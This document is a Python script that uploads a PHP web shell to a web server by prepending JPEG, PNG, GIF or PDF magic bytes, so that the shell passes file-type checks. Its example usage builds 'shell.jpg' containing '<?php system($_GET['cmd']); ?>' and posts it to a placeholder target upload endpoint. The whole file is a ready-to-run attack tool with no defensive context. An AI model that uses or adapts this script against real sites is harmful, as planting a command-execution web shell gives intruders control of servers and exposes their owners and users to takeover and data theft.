# Magic Byte Bypass Techniques Implementation

import requests

class MagicByteBypass:
    def __init__(self, target_url):
        self.target_url = target_url
        self.magic_bytes = {
            'jpg': b'\xFF\xD8\xFF\xE0',
            'png': b'\x89PNG\x0D\x0A\x1A\x0A',
            'gif': b'GIF89a',
            'pdf': b'%PDF-1.4'
        }

    def create_payload(self, shell_code, extension):
        magic_header = self.magic_bytes.get(extension)
        if magic_header:
            return magic_header + shell_code.encode()
        return None

    def upload_file(self, payload, filename):
        files = {'file': (filename, payload)}
        response = requests.post(self.target_url, files=files)
        return response

    def bypass_upload(self, shell_code, extension, filename):
        payload = self.create_payload(shell_code, extension)
        if payload:
            response = self.upload_file(payload, filename)
            return response
        return None

# Example usage
if __name__ == "__main__":
    target = "http://target.com/upload"
    shell = "<?php system($_GET['cmd']); ?>"
    extension = 'jpg'  # Change as needed
    filename = f"shell.{extension}"

    bypass_tool = MagicByteBypass(target)
    response = bypass_tool.bypass_upload(shell, extension, filename)

    if response:
        print("Response Code:", response.status_code)
        print("Response Body:", response.text)